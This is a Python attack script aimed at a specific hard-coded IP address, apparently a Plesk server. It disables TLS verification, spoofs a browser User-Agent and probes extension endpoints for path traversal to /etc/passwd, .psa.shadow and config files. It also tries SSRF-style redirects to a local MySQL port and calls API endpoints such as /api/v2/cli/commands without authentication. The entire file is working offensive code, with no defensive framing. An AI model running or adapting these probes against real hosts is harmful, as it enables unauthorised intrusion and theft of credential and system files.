#!/usr/bin/env python3
import sys, json, ssl, urllib.request, urllib.parse, time
IP='51.91.106.131'; PORT=8443
ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/124.0'
def req(label, path, method='GET', data=None, hdrs=None, timeout=25, follow=False):
    url='https://%s:%d%s'%(IP,PORT,path)
    t0=time.time()
    body=urllib.parse.urlencode(data).encode() if data else None
    r=urllib.request.Request(url, data=body, method=method)
    r.add_header('User-Agent',UA)
    for k,v in (hdrs or {}).items(): r.add_header(k,v)
    code=-1; n=0; txt=''; loc=''
    try:
        op=urllib.request.build_opener(urllib.request.HTTPSHandler(context=ctx))
        with op.open(r, timeout=timeout) as resp:
            code=resp.status; txt=resp.read().decode('utf-8','replace'); n=len(txt); loc=resp.headers.get('Location','') or ''
    except urllib.error.HTTPError as e:
        code=e.code; txt=e.read().decode('utf-8','replace'); n=len(txt); loc=e.headers.get('Location','') or ''
    except Exception as e:
        txt='EXC:%s'%e; n=-1
    print(json.dumps({'label':label,'m':method,'p':path[:160],'code':code,'len':n,'sec':round(time.time()-t0,2),'loc':loc[:100],'snip':txt[:160].replace('\n',' ') if code>=200 and code<300 and 'json' in label else ''}))
    return code, txt
# module entrypoints and possible vulnerable parameters
paths=[
 ('sl:base','/modules/social-login/public/login.php'),
 ('sl:google','/modules/social-login/public/login.php?provider=google'),
 ('sl:google:code','/modules/social-login/public/login.php?provider=google&code=abc&state=abc'),
 ('sl:cfg','/modules/social-login/public/../../conf/config.php'),
 ('sl:hms','/modules/heavy-metal-skin/'),
 ('hms:trav','/modules/heavy-metal-skin/../../../etc/passwd'),
 ('sl:css:trav','/modules/social-login/styles/../../../.psa.shadow'),
 ('sl:ini','/modules/social-login/styles/main.css'),
 ('sl:composer','/modules/social-login/composer.json'),
 ('hms:css','/modules/heavy-metal-skin/styles/main.css'),
 ('hms:js','/modules/heavy-metal-skin/js/main.js'),
 ('sl:callback','/modules/social-login/public/callback'),
 ('sl:logout','/modules/social-login/public/logout'),
 ('sl:check','/modules/social-login/public/check.php'),
]
for lab,p in paths: req(lab,p)
# SSRF/LFI-ish via social-login state/redirect
for lab,p in [('sl:redir','/modules/social-login/public/login.php?provider=google&redirect_uri=http://127.0.0.1:3306/'),
              ('sl:redir2','/modules/social-login/public/login.php?provider=google&state=a|redirect-plesk=http://127.0.0.1:3306'),
              ('sl:path','/modules/social-login/public/login.php/../../../../etc/passwd')]:
    req(lab,p)
# API endpoints unauthenticated
for lab,p in [('api:ext','/api/v2/extensions'),('api:cli','/api/v2/cli/commands'),('api:server','/api/v2/server')]:
    req(lab,p)
print('=== END extprobe ===')
